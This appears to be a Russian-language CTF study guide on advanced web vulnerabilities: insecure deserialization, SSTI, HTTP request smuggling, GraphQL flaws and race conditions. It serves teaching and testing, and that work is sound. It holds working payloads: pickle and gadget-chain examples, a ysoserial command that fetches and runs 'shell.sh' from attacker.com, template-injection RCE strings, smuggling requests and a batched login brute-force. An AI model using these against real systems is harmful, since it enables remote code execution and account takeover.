# 04. Продвинутый веб: Deserialization, SSTI, HTTP Smuggling, GraphQL, Race Conditions

## 1. Insecure Deserialization

### Концепция
Сериализация превращает объект в поток байт для хранения/передачи, десериализация — обратный процесс. Если приложение десериализует **непроверенные данные от пользователя**, атакующий может сконструировать вредоносный сериализованный объект, который при восстановлении выполнит произвольный код (через "магические методы", вызываемые автоматически при создании/уничтожении объекта).

### PHP — `unserialize()`
```php
class FileHandler {
    public $filename;
    public function __destruct() {
        unlink($this->filename);   // вызывается автоматически при уничтожении объекта
    }
}
```
Если приложение делает `unserialize($_COOKIE['data'])`, атакующий может передать сериализованный объект `FileHandler` с `filename = "/var/www/html/important.php"` — при уничтожении объекта вызовется `unlink()` и удалит произвольный файл. Более опасные "gadget chains" (цепочки классов с магическими методами `__wakeup`, `__destruct`, `__toString`) могут приводить к RCE, если в приложении есть подходящие классы.

```bash
# Поиск payload'ов для известных PHP-фреймворков (готовые gadget chains)
# Инструмент: PHPGGC (PHP Generic Gadget Chains)
phpggc Laravel/RCE1 system 'id' -b     # генерирует payload, автоматически base64-кодирует
```

### Python — `pickle`
```python
import pickle
import os

class Exploit:
    def __reduce__(self):
        return (os.system, ("whoami",))    # __reduce__ вызывается при pickle.loads()

payload = pickle.dumps(Exploit())
# если приложение делает pickle.loads(user_controlled_data) — выполнится os.system("whoami")
```
**Правило:** `pickle.loads()` на непроверенных данных — прямая RCE-уязвимость по дизайну. Используй `json` для данных, приходящих от пользователя.

### Java — deserialization (частая находка в hard-комнатах с Java-стеком)
Инструмент **ysoserial** генерирует готовые gadget chains для известных Java-библиотек (Commons Collections, Spring, Hibernate):
```bash
java -jar ysoserial.jar CommonsCollections6 'curl attacker.com/shell.sh|bash' > payload.bin
```
Признак уязвимости в трафике — сериализованные Java-объекты начинаются с байтов `AC ED 00 05` (magic bytes) или, в base64, часто с `rO0`.

### Как распознать потенциальную уязвимость
- Cookie/параметр выглядит как непонятная бинарная/base64 строка большой длины
- Java-стек: заголовок `Content-Type: application/x-java-serialized-object`
- PHP: параметр начинается с `O:` (объект), `a:` (массив) в сериализованном формате — характерная сигнатура `unserialize()`

---

## 2. SSTI (Server-Side Template Injection)

### Концепция
Шаблонизаторы (Jinja2, Twig, FreeMarker, Velocity) позволяют встраивать логику прямо в шаблон. Если пользовательский ввод **напрямую** попадает в рендеринг шаблона (а не только в переменную шаблона), можно выполнить произвольный код шаблонизатора.

### Обнаружение (универсальный тест)
```
Ввод: {{7*7}}
Если в ответе видно 49 — вероятна SSTI (не просто отражённый XSS)
```

### Jinja2 (Python/Flask) — путь к RCE
```
{{7*7}}                             → 49 (подтверждение SSTI)
{{config}}                            → раскрытие конфигурации Flask
{{ self.__init__.__globals__.__builtins__ }}
{{ ''.__class__.__mro__[1].__subclasses__() }}   → поиск класса, дающего доступ к os

Финальный RCE-payload (пример):
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

### Twig (PHP)
```
{{7*7}}                           → 49
{{['id']|filter('system')}}         → RCE через встроенный filter
```

### FreeMarker (Java)
```
<#assign ex = "freemarker.template.utility.Execute"?new()>
${ex("id")}
```

### Разница SSTI vs XSS (важно для правильной диагностики)
XSS выполняется **в браузере жертвы** на клиенте. SSTI выполняется **на сервере** — потенциально гораздо опаснее (прямой RCE на сервере вместо кражи cookie в браузере другого пользователя).

---

## 3. HTTP Request Smuggling

### Концепция
Возникает, когда **frontend (прокси/CDN/load balancer) и backend-сервер по-разному интерпретируют границы HTTP-запроса**, особенно при одновременном наличии заголовков `Content-Length` и `Transfer-Encoding: chunked` в одном запросе.

### CL.TE (Content-Length используется frontend, Transfer-Encoding используется backend)
```http
POST / HTTP/1.1
Host: target.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```
Frontend видит `Content-Length: 13` и пересылает первые 13 байт как один запрос. Backend, ориентируясь на `Transfer-Encoding: chunked`, видит `0\r\n\r\n` как конец текущего запроса (chunk нулевой длины) — а `SMUGGLED` остаётся "в очереди" и **приклеивается к началу СЛЕДУЮЩЕГО запроса от другого пользователя**, обрабатываемого тем же backend-соединением (keep-alive).

### TE.CL (обратная ситуация)
Frontend доверяет `Transfer-Encoding`, backend — `Content-Length`. Похожая логика, но приводит к рассинхронизации в обратную сторону.

### Практическое применение
- Кража cookie/сессий других пользователей (внедрённый запрос "приклеивается" к чужому)
- Обход контролей безопасности на frontend (WAF видит один запрос, backend обрабатывает "спрятанный" второй)
- Cache poisoning — отравление кэша ответом, который увидят все последующие пользователи

### Обнаружение (базовый тест на задержку)
```http
POST / HTTP/1.1
Host: target.com
Content-Length: 4
Transfer-Encoding: chunked

1
A
X
```
Если backend интерпретирует это как chunked (ожидает больше данных, которых не будет) — запрос "зависнет" (timeout), в отличие от нормальной обработки frontend'ом — разница во времени ответа сигнализирует о рассинхронизации.

**Инструмент:** Burp Suite extension **HTTP Request Smuggler**, или ручное тестирование через Burp Repeater с отключённым "Update Content-Length" и "Normalize HTTP".

---

## 4. GraphQL-специфичные уязвимости

### Introspection — разведка схемы API
Если introspection не отключён на проде, можно запросить **полную структуру API** (все доступные запросы, мутации, поля, типы) одним запросом:
```graphql
{
  __schema {
    types {
      name
      fields {
        name
      }
    }
  }
}
```
Это резко упрощает разведку по сравнению с REST API, где эндпоинты нужно перебирать/угадывать.

### Batching атаки (обход rate limiting)
GraphQL позволяет отправить **множество запросов в одном HTTP-запросе** — если rate limiting считает только количество HTTP-запросов (а не GraphQL-операций внутри), можно обойти защиту от брутфорса:
```graphql
mutation {
  a1: login(username: "admin", password: "pass1") { token }
  a2: login(username: "admin", password: "pass2") { token }
  a3: login(username: "admin", password: "pass3") { token }
  # ... тысячи попыток в одном HTTP-запросе
}
```

### Excessive Data Exposure / Broken Access Control
Часто GraphQL-резолверы возвращают **все** поля объекта на бэкенде и полагаются на фронтенд, чтобы не запрашивать лишнее — атакующий, отправляя произвольный запрос напрямую к API, может запросить поля, не показываемые в обычном интерфейсе (например, `passwordHash`, `internalNotes`).

### Nested Query / DoS через глубокую вложенность
```graphql
query {
  user {
    friends {
      friends {
        friends {
          friends { ... }   # экспоненциальный рост нагрузки на сервер
        }
      }
    }
  }
}
```

---

## 5. Race Conditions

### Концепция
Уязвимость возникает, когда приложение выполняет проверку и последующее действие **не атомарно** — между проверкой (например, "хватает ли баланса на счету") и действием (списание средств) есть временное окно, в которое можно "втиснуть" параллельный запрос.

### Классический пример: multiple redemption
```
Проверка: "у пользователя есть 1 неиспользованный купон" → OK
Действие: "применить купон, уменьшить счётчик"

Если отправить 50 одновременных запросов на применение купона до того,
как первый запрос успеет уменьшить счётчик — все 50 могут пройти проверку "купон ещё не использован"
```

### Практическое тестирование (Burp Suite)
Burp Suite имеет специальный **Turbo Intruder** (расширение) для отправки множества запросов **максимально одновременно** (минимизируя сетевую задержку между ними, часто через одно TCP-соединение и HTTP/2 multiplexing), что критично для успешной эксплуатации узкого race window.

```python
# Пример скрипта Turbo Intruder для race condition
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=30, engine=Engine.THREADED)
    for i in range(30):
        engine.queue(target.req, gate="race1")
    engine.openGate("race1")     # отправить все 30 запросов одновременно

def handleResponse(req, interesting):
    table.add(req)
```

### Частые находки в CTF-комнатах
- Множественное применение одноразового промокода/бонуса
- Обход лимита попыток (rate limiting) через параллельные запросы, обрабатываемые до обновления счётчика
- Двойное списание/перевод средств
- Обход проверки уникальности (регистрация двух аккаунтов с одинаковым email за счёт гонки)

---

## 6. Сводная таблица: как распознать каждый класс

| Симптом | Вероятная уязвимость |
|---|---|
| Cookie/параметр — длинная непонятная base64/бинарная строка | Insecure Deserialization |
| Ввод отражается и вычисляется как выражение (`{{7*7}}` → 49) | SSTI |
| Frontend/backend по-разному считают длину тела запроса, странные задержки | HTTP Request Smuggling |
| API на `/graphql`, введён `__schema` запрос — работает | GraphQL Introspection доступен |
| Функционал с балансом/купоном/лимитом, чувствительный к скорости | Race Condition |
